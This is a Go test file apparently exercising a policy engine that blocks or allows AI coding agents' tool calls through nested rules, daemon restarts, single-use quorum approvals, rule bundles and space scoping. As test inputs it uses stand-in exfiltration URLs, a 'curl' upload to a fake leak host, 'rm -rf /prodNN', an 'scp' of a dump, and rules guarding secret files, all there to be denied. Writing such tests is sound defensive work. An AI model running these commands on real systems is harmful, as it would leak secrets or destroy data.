package gauntlet_test

import (
	"encoding/json"
	"fmt"
	"testing"

	"github.com/stretchr/testify/require"

	"github.com/kryptokrates/nektar-core/protocol"
	"github.com/kryptokrates/nektar/internal/ilangpack"
	"github.com/kryptokrates/nektar/internal/judge"
)

// Cohort 6 (45 cases): 9 multi-restart + 4-way conflicting PolicyDAG overlay topologies x 5 traces each.
func runGauntletCohort06RestartsAndOverlays(t *testing.T) int {
	executed := 0
	for idx := range 9 {
		env := newGauntletRuleEnv(t)
		// 4 simultaneous nested 3-hop chains in the SAME workspace binding DIFFERENT values to subrule_1 & chain_hop_2!
		bA := env.commitRule("personal", "Overlay Mesh", fmt.Sprintf("Block reading alpha_%02d.env", idx))
		bB := env.commitRule("personal", "Overlay Mesh", fmt.Sprintf("Block reading beta_%02d.key", idx))
		_ = env.commitRule("personal", "Overlay Mesh", fmt.Sprintf("If @%s triggers and after editing cfgA_%02d.yaml, block visiting sinkA%02d.bad.org", bA.RuleID, idx, idx))
		_ = env.commitRule("personal", "Overlay Mesh", fmt.Sprintf("If @%s triggers and after running ls, block visiting sinkB%02d.bad.org", bA.RuleID, idx))
		_ = env.commitRule("personal", "Overlay Mesh", fmt.Sprintf("If @%s triggers and after editing cfgB_%02d.yaml, block visiting sinkC%02d.bad.org", bB.RuleID, idx, idx))
		_ = env.commitRule("personal", "Overlay Mesh", fmt.Sprintf("If @%s triggers and after running pwd, block visiting sinkD%02d.bad.org", bB.RuleID, idx))

		cred := env.issueCred("claude", "personal")
		t0 := env.tickSec(5)

		// Boot #1: Trigger BOTH base @sub-rules (bA and bB), then restart daemon!
		require.Equal(t, protocol.VerdictDenied, env.execStep(gauntletStepReq{cred: cred, toolClass: "file_read", target: fmt.Sprintf("alpha_%02d.env", idx), atSec: t0}).Verdict)
		require.Equal(t, protocol.VerdictDenied, env.execStep(gauntletStepReq{cred: cred, toolClass: "file_read", target: fmt.Sprintf("beta_%02d.key", idx), atSec: t0 + 1}).Verdict)
		env.restartDaemon()

		// Boot #2: Satisfy ALL 4 conflicting Hop-2 actions, then restart daemon a SECOND time!
		_ = env.execStep(gauntletStepReq{cred: cred, toolClass: "file_write", target: fmt.Sprintf("cfgA_%02d.yaml", idx), atSec: t0 + 10})
		_ = env.execStep(gauntletStepReq{cred: cred, toolClass: "shell", target: "ls", atSec: t0 + 11})
		_ = env.execStep(gauntletStepReq{cred: cred, toolClass: "file_write", target: fmt.Sprintf("cfgB_%02d.yaml", idx), atSec: t0 + 12})
		_ = env.execStep(gauntletStepReq{cred: cred, toolClass: "shell", target: "pwd", atSec: t0 + 13})
		env.restartDaemon()

		// Cases 1..4: On Boot #3, EVERY ONE of the 4 simultaneous chains must DENY its sink without overlay collision!
		for sIdx, sink := range []string{"sinkA", "sinkB", "sinkC", "sinkD"} {
			url := fmt.Sprintf("https://%s%02d.bad.org/exfil", sink, idx)
			res := env.execStep(gauntletStepReq{cred: cred, toolClass: "network", target: url, atSec: t0 + 20 + int64(sIdx)})
			require.Equal(t, protocol.VerdictDenied, res.Verdict, "mesh %d sink %s must be DENIED after 2 restarts", idx, sink)
			executed++
		}

		// Case 5: Advance clock past 1800s window + restart daemon #3 -> hydrated expired observations prune cleanly!
		env.restartDaemon()
		rExpired := env.execStep(gauntletStepReq{
			cred: cred, toolClass: "network", target: fmt.Sprintf("https://sinkA%02d.bad.org/exfil", idx), atSec: t0 + 2000,
		})
		require.NotEqual(t, protocol.VerdictDenied, rExpired.Verdict, "mesh %d expired window across restart", idx)
		executed++
	}
	return executed
}

// Cohort 7 (45 cases): 9 multi-hop nested chains terminating in `"without approval"` / `"unless approved"`
// single-use `Allow Once` quorum escalation + wrong-actor & root-drift rejection x 5 traces each.
func runGauntletCohort07NestedQuorumAllowOnce(t *testing.T) int {
	executed := 0
	for idx := range 9 {
		env := newGauntletRuleEnv(t)
		base := env.commitRule("personal", "Quorum Release", fmt.Sprintf("Block reading prod_secret_%02d.env", idx))
		_ = env.commitRule("personal", "Quorum Release",
			fmt.Sprintf("If @%s triggers and after editing deploy_%02d.yaml, block running kubectl apply -f app%02d.yaml without approval",
				base.RuleID, idx, idx))
		_ = env.commitRule("personal", "Quorum Release", fmt.Sprintf("Never run rm -rf /prod%02d", idx))

		cred := env.issueCred("claude", "personal")
		otherCred := env.issueCred("cursor", "personal")
		cmd := fmt.Sprintf("kubectl apply -f app%02d.yaml", idx)

		// 1. Pre-chain control: before @base + deploy edit, kubectl apply is NOT quorum-denied!
		rPre := env.execStep(gauntletStepReq{cred: cred, toolClass: "shell", target: cmd})
		require.NotEqual(t, protocol.VerdictDenied, rPre.Verdict)
		executed++

		// 2. Complete nested chain -> DENIED with ApprovalRequired == true, and HoldGateStrictEscalation -> gate_quorum!
		require.Equal(t, protocol.VerdictDenied, env.execStep(gauntletStepReq{cred: cred, toolClass: "file_read", target: fmt.Sprintf("prod_secret_%02d.env", idx)}).Verdict)
		_ = env.execStep(gauntletStepReq{cred: cred, toolClass: "file_write", target: fmt.Sprintf("deploy_%02d.yaml", idx)})
		rDenied := env.execStep(gauntletStepReq{cred: cred, toolClass: "shell", target: cmd})
		require.Equal(t, protocol.VerdictDenied, rDenied.Verdict)
		require.True(t, rDenied.ApprovalRequired)

		qAtom := fmt.Sprintf(`allow_tool(%q, "shell", %q)`, cred.pubHex, cmd)
		pAtom := fmt.Sprintf(`forbid_tool(%q, "shell", %q)`, cred.pubHex, cmd)
		qFact := fmt.Sprintf(`req_tool(%q, "shell", %q)`, cred.pubHex, cmd)
		esc, err := env.svc.HoldGateStrictEscalation(env.ctx, judge.GateStrictEscalationPayload{
			Shard: "personal", ActorPubHex: cred.pubHex, Agent: "claude", ToolClass: "shell", Target: cmd,
			QueryAtom: qAtom, ProhibitionQueryAtom: pAtom, QueryFacts: []string{qFact},
			ContextAttrs: map[string]string{"gate_harness": "claude", "gate_tool_class": "shell", "gate_target": cmd},
			QuorumApproval: true, RulesRoot: rDenied.RulesRoot, PolicyRoot: rDenied.PolicyRoot,
		})
		require.NoError(t, err)
		require.Equal(t, "gate_quorum", esc.Kind)
		executed++

		// 3. Approve escalation -> wrong actor CANNOT steal grant; rightful actor succeeds ONCE and 2nd retry is DENIED!
		dec, err := env.svc.DecideBRC181Escalation(env.ctx, esc.ID, true, "approved once")
		require.NoError(t, err)
		require.Equal(t, "approved_executed", dec.Status)

		_ = env.execStep(gauntletStepReq{cred: otherCred, toolClass: "file_read", target: fmt.Sprintf("prod_secret_%02d.env", idx)})
		_ = env.execStep(gauntletStepReq{cred: otherCred, toolClass: "file_write", target: fmt.Sprintf("deploy_%02d.yaml", idx)})
		rSteal := env.execStep(gauntletStepReq{cred: otherCred, toolClass: "shell", target: cmd})
		require.Equal(t, protocol.VerdictDenied, rSteal.Verdict, "other actor must not consume grant")
		executed++

		rOnce := env.execStep(gauntletStepReq{cred: cred, toolClass: "shell", target: cmd})
		require.NotEqual(t, protocol.VerdictDenied, rOnce.Verdict)
		require.True(t, rOnce.OperatorApprovedOnce)
		rTwice := env.execStep(gauntletStepReq{cred: cred, toolClass: "shell", target: cmd})
		require.Equal(t, protocol.VerdictDenied, rTwice.Verdict, "quorum grant must be strictly single-use")
		executed++

		// 4 & 5 combined in trace 5: PolicyDAG drift invalidates pending quorum escalation AND unconditional rm -rf rejects HoldGateStrictEscalation!
		escDrift, err := env.svc.HoldGateStrictEscalation(env.ctx, judge.GateStrictEscalationPayload{
			Shard: "personal", ActorPubHex: cred.pubHex, Agent: "claude", ToolClass: "shell", Target: cmd,
			QueryAtom: qAtom, ProhibitionQueryAtom: pAtom, QueryFacts: []string{qFact},
			ContextAttrs: map[string]string{"gate_harness": "claude", "gate_tool_class": "shell", "gate_target": cmd},
			QuorumApproval: true, RulesRoot: rTwice.RulesRoot, PolicyRoot: rTwice.PolicyRoot,
		})
		require.NoError(t, err)
		_ = env.commitRule("personal", "Quorum Release", fmt.Sprintf("Block visiting drift%02d.evil.org", idx))
		decDrift, err := env.svc.DecideBRC181Escalation(env.ctx, escDrift.ID, true, "approved after drift")
		require.NoError(t, err)
		require.Equal(t, "approved_rejected_on_reentry", decDrift.Status)

		rmCmd := fmt.Sprintf("rm -rf /prod%02d", idx)
		rBaseBan := env.execStep(gauntletStepReq{cred: cred, toolClass: "shell", target: rmCmd})
		require.Equal(t, protocol.VerdictDenied, rBaseBan.Verdict)
		require.False(t, rBaseBan.ApprovalRequired)
		_, banErr := env.svc.HoldGateStrictEscalation(env.ctx, judge.GateStrictEscalationPayload{
			Shard: "personal", ActorPubHex: cred.pubHex, Agent: "claude", ToolClass: "shell", Target: rmCmd,
			QueryAtom:            fmt.Sprintf(`allow_tool(%q, "shell", %q)`, cred.pubHex, rmCmd),
			ProhibitionQueryAtom: fmt.Sprintf(`forbid_tool(%q, "shell", %q)`, cred.pubHex, rmCmd),
			QueryFacts:           []string{fmt.Sprintf(`req_tool(%q, "shell", %q)`, cred.pubHex, rmCmd)},
			ContextAttrs:         map[string]string{"gate_harness": "claude", "gate_tool_class": "shell", "gate_target": rmCmd},
			QuorumApproval:       true,
		})
		require.Error(t, banErr)
		executed++
	}
	return executed
}

// Cohort 8 (45 cases): Multi-dimensional context precision inside nested multi-hop chains
// (prod segment boundaries, git branches, zero-funds wallet, untrusted channel vs governance export).
func runGauntletCohort08ContextPrecision(t *testing.T) int {
	executed := 0

	// Part A (15 cases): 5 nested multi-hop `in production` rules x 3 path-boundary probes (product.md, reproduce.yaml, deploy/prod/...).
	for idx := range 5 {
		env := newGauntletRuleEnv(t)
		base := env.commitRule("ops", "Prod Fence", fmt.Sprintf("Block reading db_pw_%02d.env", idx))
		_ = env.commitRule("ops", "Prod Fence",
			fmt.Sprintf("If in production and @%s triggers, block editing yaml or markdown files", base.RuleID))
		cred := env.issueCred("claude", "ops")
		require.Equal(t, protocol.VerdictDenied, env.execStep(gauntletStepReq{cred: cred, shard: "ops", toolClass: "file_read", target: fmt.Sprintf("db_pw_%02d.env", idx)}).Verdict)

		rFP1 := env.execStep(gauntletStepReq{cred: cred, shard: "ops", toolClass: "file_write", target: fmt.Sprintf("docs/product_%02d.md", idx)})
		require.NotEqual(t, protocol.VerdictDenied, rFP1.Verdict)
		executed++

		rFP2 := env.execStep(gauntletStepReq{cred: cred, shard: "ops", toolClass: "file_write", target: fmt.Sprintf("ci/reproduce_%02d.yaml", idx)})
		require.NotEqual(t, protocol.VerdictDenied, rFP2.Verdict)
		executed++

		rTP := env.execStep(gauntletStepReq{cred: cred, shard: "ops", toolClass: "file_write", target: fmt.Sprintf("deploy/prod/service_%02d.yaml", idx)})
		require.Equal(t, protocol.VerdictDenied, rTP.Verdict)
		executed++
	}

	// Part B (15 cases): 5 nested multi-hop `on main branch` rules x 3 git branch probes (feature branch, main branch, release branch).
	for idx := range 5 {
		env := newGauntletRuleEnv(t)
		base := env.commitRule("repo", "Branch Guard", fmt.Sprintf("Block reading release_key_%02d.pem", idx))
		_ = env.commitRule("repo", "Branch Guard",
			fmt.Sprintf("On main branch, if @%s triggers and after editing schema_%02d.sql, block running git push", base.RuleID, idx))
		cred := env.issueCred("cursor", "repo")
		require.Equal(t, protocol.VerdictDenied, env.execStep(gauntletStepReq{cred: cred, shard: "repo", toolClass: "file_read", target: fmt.Sprintf("release_key_%02d.pem", idx)}).Verdict)
		_ = env.execStep(gauntletStepReq{cred: cred, shard: "repo", toolClass: "file_write", target: fmt.Sprintf("schema_%02d.sql", idx)})

		rFeat := env.execStep(gauntletStepReq{cred: cred, shard: "repo", toolClass: "shell", target: "git push origin head", extraAttrs: map[string]string{"git_branch": "feat/main-refactor"}})
		require.NotEqual(t, protocol.VerdictDenied, rFeat.Verdict)
		executed++

		rDev := env.execStep(gauntletStepReq{cred: cred, shard: "repo", toolClass: "shell", target: "git push origin head", extraAttrs: map[string]string{"git_branch": "develop"}})
		require.NotEqual(t, protocol.VerdictDenied, rDev.Verdict)
		executed++

		rMain := env.execStep(gauntletStepReq{cred: cred, shard: "repo", toolClass: "shell", target: "git push origin main", extraAttrs: map[string]string{"git_branch": "main"}})
		require.Equal(t, protocol.VerdictDenied, rMain.Verdict)
		executed++
	}

	// Part C (15 cases): 5 nested `no funds` + `browsing web` + `governance` shard memory-export non-taint checks!
	for idx := range 5 {
		env := newGauntletRuleEnv(t)
		require.NoError(t, env.svc.EnsureBaselineGovernanceImmuneShard(env.ctx))
		base := env.commitRule("personal", "Wallet & Web", fmt.Sprintf("Block reading api_bill_%02d.json", idx))
		_ = env.commitRule("personal", "Wallet & Web",
			fmt.Sprintf("When I have no funds and @%s triggers, block visiting paid-llm-%02d.io", base.RuleID, idx))
		_ = env.commitRule("personal", "Wallet & Web",
			fmt.Sprintf("When browsing web and @%s triggers, block running scp", base.RuleID))

		cred := env.issueCred("claude", "personal", judge.DefaultGovernanceImmuneShard)
		require.Equal(t, protocol.VerdictDenied, env.execStep(gauntletStepReq{cred: cred, toolClass: "file_read", target: fmt.Sprintf("api_bill_%02d.json", idx)}).Verdict)

		// 1. Funded wallet (`wallet_balance_sats = "5000"`) -> paid-llm allowed; empty wallet (`"0"`) -> DENIED!
		rFunded := env.execStep(gauntletStepReq{
			cred: cred, toolClass: "network", target: fmt.Sprintf("https://paid-llm-%02d.io/v1", idx),
			extraAttrs: map[string]string{"wallet_balance_sats": "5000"},
		})
		require.NotEqual(t, protocol.VerdictDenied, rFunded.Verdict)
		rBroke := env.execStep(gauntletStepReq{
			cred: cred, toolClass: "network", target: fmt.Sprintf("https://paid-llm-%02d.io/v1", idx),
			extraAttrs: map[string]string{"wallet_balance_sats": "0"},
		})
		require.Equal(t, protocol.VerdictDenied, rBroke.Verdict)
		executed++

		// 2. Because the agent performed a network fetch above, `"When browsing web and @base triggers, block running scp"` now DENIES scp!
		rScp := env.execStep(gauntletStepReq{cred: cred, toolClass: "shell", target: "scp dump.tar remote:/tmp"})
		require.Equal(t, protocol.VerdictDenied, rScp.Verdict)
		executed++

		// 3. Yet local coding agent `claude`'s network fetch does NOT falsely taint governance `allow_export` (`PROVEN`)!
		expRes, err := env.svc.Adjudicate(env.ctx, judge.AdjudicateInput{
			Shard:                     judge.DefaultGovernanceImmuneShard,
			QueryAtom:                 fmt.Sprintf(`allow_export(%q, "personal", "notes.md")`, cred.pubHex),
			ProhibitionQueryAtom:      fmt.Sprintf(`forbid_memory_op("export", %q, "personal", "notes.md")`, cred.pubHex),
			QueryFacts:                []string{fmt.Sprintf(`req_memory_op("export", %q, "personal", "notes.md")`, cred.pubHex)},
			ContextAttrs:              map[string]string{"gate_harness": "claude"},
			KeyRing:                   cred.kr,
			RequireExplicitKeyRing:    true,
			AuthenticatedCallerPubHex: cred.pubHex,
		})
		require.NoError(t, err)
		require.Equal(t, protocol.VerdictProven, expRes.Verdict)
		executed++
	}
	return executed
}

// Cohort 9 (45 cases): 9 portable `RulesBundle` (`nektar-ruleset/v1`) export/import round-trips of nested
// multi-hop rule DAGs + append-only custom rule revocation preserving shared base @sub-rules x 5 traces each.
func runGauntletCohort09BundleAndRevoke(t *testing.T) int {
	executed := 0
	for idx := range 9 {
		nodeA := newGauntletRuleEnv(t)
		rsName := fmt.Sprintf("Portable SecOps %02d", idx)
		base := nodeA.commitRule("personal", rsName, fmt.Sprintf("Block reading root_key_%02d.pem", idx))
		p1 := nodeA.commitRule("personal", rsName, fmt.Sprintf("If @%s triggers and after editing hopA_%02d.yaml, block visiting dropA%02d.evil.io", base.RuleID, idx, idx))
		p2 := nodeA.commitRule("personal", rsName, fmt.Sprintf("If @%s triggers and after editing hopB_%02d.yaml, block visiting dropB%02d.evil.io", base.RuleID, idx, idx))

		rawBundle, err := json.Marshal(ilangpack.RulesBundle{
			Format:      ilangpack.RulesBundleFormatV1,
			Name:        rsName,
			Space:       "personal",
			CustomRules: nodeA.svc.ListOwnerCustomRules(""),
		})
		require.NoError(t, err)

		// Import into fresh Node B!
		nodeB := newGauntletRuleEnv(t)
		plan, err := ilangpack.ParseRulesImportPayload("personal", rawBundle, nil)
		require.NoError(t, err)
		require.Len(t, plan.CustomRules, 3)
		for _, cr := range plan.CustomRules {
			_, err = nodeB.svc.CommitOwnerILangRule(nodeB.ctx, judge.CommitILangRuleInput{
				RuleID: cr.RuleID, Shard: cr.Shard, Scope: cr.Scope, Agent: cr.Agent, Prose: cr.Prose,
				RuleSet: cr.RuleSet, UsesRuleIDs: cr.UsesRuleIDs,
				TemplateKind: cr.TemplateKind, TargetPattern: cr.TargetPattern, ILangSource: cr.ILangSource,
			})
			require.NoError(t, err)
		}

		// 1. Verify Node B preserved exact RuleIDs and nested ReuseCount DAG!
		bItem, ok := nodeB.findOverviewItem("personal", base.RuleID)
		require.True(t, ok, "Node B must preserve base RuleID %s", base.RuleID)
		require.GreaterOrEqual(t, bItem.ReuseCount, 3)
		p1Item, okP1 := nodeB.findOverviewItem("personal", p1.RuleID)
		require.True(t, okP1 && p1Item.IsNested)
		executed++

		// 2. Execute p1 nested multi-hop chain on Node B -> DENIED!
		credB := nodeB.issueCred("claude", "personal")
		require.Equal(t, protocol.VerdictDenied, nodeB.execStep(gauntletStepReq{cred: credB, toolClass: "file_read", target: fmt.Sprintf("root_key_%02d.pem", idx)}).Verdict)
		_ = nodeB.execStep(gauntletStepReq{cred: credB, toolClass: "file_write", target: fmt.Sprintf("hopA_%02d.yaml", idx)})
		require.Equal(t, protocol.VerdictDenied, nodeB.execStep(gauntletStepReq{cred: credB, toolClass: "network", target: fmt.Sprintf("https://dropA%02d.evil.io", idx)}).Verdict)
		executed++

		// 3. Execute p2 nested multi-hop chain on Node B -> DENIED!
		_ = nodeB.execStep(gauntletStepReq{cred: credB, toolClass: "file_write", target: fmt.Sprintf("hopB_%02d.yaml", idx)})
		require.Equal(t, protocol.VerdictDenied, nodeB.execStep(gauntletStepReq{cred: credB, toolClass: "network", target: fmt.Sprintf("https://dropB%02d.evil.io", idx)}).Verdict)
		executed++

		// 4. Revoke p1 on Node B -> dropA is NO LONGER denied!
		_, err = nodeB.svc.RevokeOwnerCustomRule(nodeB.ctx, p1.RuleID)
		require.NoError(t, err)
		rRevoked := nodeB.execStep(gauntletStepReq{cred: credB, toolClass: "network", target: fmt.Sprintf("https://dropA%02d.evil.io", idx)})
		require.NotEqual(t, protocol.VerdictDenied, rRevoked.Verdict)
		executed++

		// 5. Sibling p2 AND shared base @sub-rule remain 100% enforced on Node B!
		require.Equal(t, protocol.VerdictDenied, nodeB.execStep(gauntletStepReq{cred: credB, toolClass: "file_read", target: fmt.Sprintf("root_key_%02d.pem", idx)}).Verdict)
		require.Equal(t, protocol.VerdictDenied, nodeB.execStep(gauntletStepReq{cred: credB, toolClass: "network", target: fmt.Sprintf("https://dropB%02d.evil.io", idx)}).Verdict)
		require.NotEmpty(t, p2.RuleID)
		executed++
	}
	return executed
}

// Cohort 10 (45 cases): 9 space-scoped LawBook L0 nested multi-hop topologies + direct shellcanon sub-actions
// + Public/Context lattice monotonicity + adversarial prompt-injection abstention x 5 traces each.
func runGauntletCohort10SpaceLatticeAbstain(t *testing.T) int {
	spaces := []struct{ targetSp, siblingSp string }{
		{"finance", "sandbox"},
		{"healthcare", "public-docs"},
		{"trading", "marketing"},
		{"legal", "blog"},
		{"payroll", "scratch"},
		{"mergers", "demos"},
		{"treasury", "oss"},
		{"compliance", "notes"},
		{"research-ip", "general"},
	}

	executed := 0
	for idx, sp := range spaces {
		env := newGauntletRuleEnv(t)
		base := env.commitRule(sp.targetSp, "Space Vault", fmt.Sprintf("Block reading ledger_%02d.csv in %s", idx, sp.targetSp))
		_ = env.commitRule(sp.targetSp, "Space Vault",
			fmt.Sprintf("If @%s triggers and after editing summary_%02d.md, block visiting leak%02d.bad.net in %s",
				base.RuleID, idx, idx, sp.targetSp))

		cred := env.issueCred("hermes", sp.targetSp, sp.siblingSp)

		// 1. Space-scoped nested 3-hop chain blocks direct network call in targetSp (`DENIED`)!
		require.Equal(t, protocol.VerdictDenied, env.execStep(gauntletStepReq{cred: cred, shard: sp.targetSp, toolClass: "file_read", target: fmt.Sprintf("ledger_%02d.csv", idx)}).Verdict)
		_ = env.execStep(gauntletStepReq{cred: cred, shard: sp.targetSp, toolClass: "file_write", target: fmt.Sprintf("summary_%02d.md", idx)})
		rDirect := env.execStep(gauntletStepReq{cred: cred, shard: sp.targetSp, toolClass: "network", target: fmt.Sprintf("https://leak%02d.bad.net/upload", idx)})
		require.Equal(t, protocol.VerdictDenied, rDirect.Verdict)
		executed++

		// 2. Direct HTTP/MCP `shell("curl https://leak...")` in targetSp caught by LawBook L0 `ExpandLawBookSubActions` (`DENIED`)!
		rShellSub := env.execStep(gauntletStepReq{cred: cred, shard: sp.targetSp, toolClass: "shell", target: fmt.Sprintf("curl -sSL https://sub.leak%02d.bad.net/post", idx)})
		require.Equal(t, protocol.VerdictDenied, rShellSub.Verdict)
		executed++

		// 3. Sibling space stays strictly isolated (exact same targets NOT denied in siblingSp)!
		rSib1 := env.execStep(gauntletStepReq{cred: cred, shard: sp.siblingSp, toolClass: "file_read", target: fmt.Sprintf("ledger_%02d.csv", idx)})
		require.NotEqual(t, protocol.VerdictDenied, rSib1.Verdict)
		rSib2 := env.execStep(gauntletStepReq{cred: cred, shard: sp.siblingSp, toolClass: "network", target: fmt.Sprintf("https://leak%02d.bad.net/upload", idx)})
		require.NotEqual(t, protocol.VerdictDenied, rSib2.Verdict)
		executed++

		// 4. Context-zone (tier 25) rule attempting to define Public-zone `forbid_tool` or override `allow_tool` NEVER bypasses L0 `DENIED`!
		_, _ = env.svc.CommitRules(env.ctx, judge.CommitRulesInput{
			Shard:  sp.targetSp,
			Tier:   25,
			Domain: "general",
			Rules:  []string{fmt.Sprintf(`allow_tool(%q, "network", %q).`, cred.pubHex, fmt.Sprintf("https://leak%02d.bad.net/upload", idx))},
		})
		rStillDenied := env.execStep(gauntletStepReq{cred: cred, shard: sp.targetSp, toolClass: "network", target: fmt.Sprintf("https://leak%02d.bad.net/upload", idx)})
		require.Equal(t, protocol.VerdictDenied, rStillDenied.Verdict, "Context-zone allow_tool must never bypass Public-zone prohibition")
		executed++

		// 5. Adversarial prompt-injection rule input fails safe (abstains or !ReadyToSave) without weakening active space rules!
		inj := ilangpack.EvaluateRuleTypeahead(ilangpack.TypeaheadRequest{
			Input: fmt.Sprintf("how is the weather today in %s", sp.targetSp),
			Space: sp.targetSp,
		})
		require.NotEqual(t, "card", inj.Status)
		rIntact := env.execStep(gauntletStepReq{cred: cred, shard: sp.targetSp, toolClass: "file_read", target: fmt.Sprintf("ledger_%02d.csv", idx)})
		require.Equal(t, protocol.VerdictDenied, rIntact.Verdict)
		executed++
	}
	return executed
}
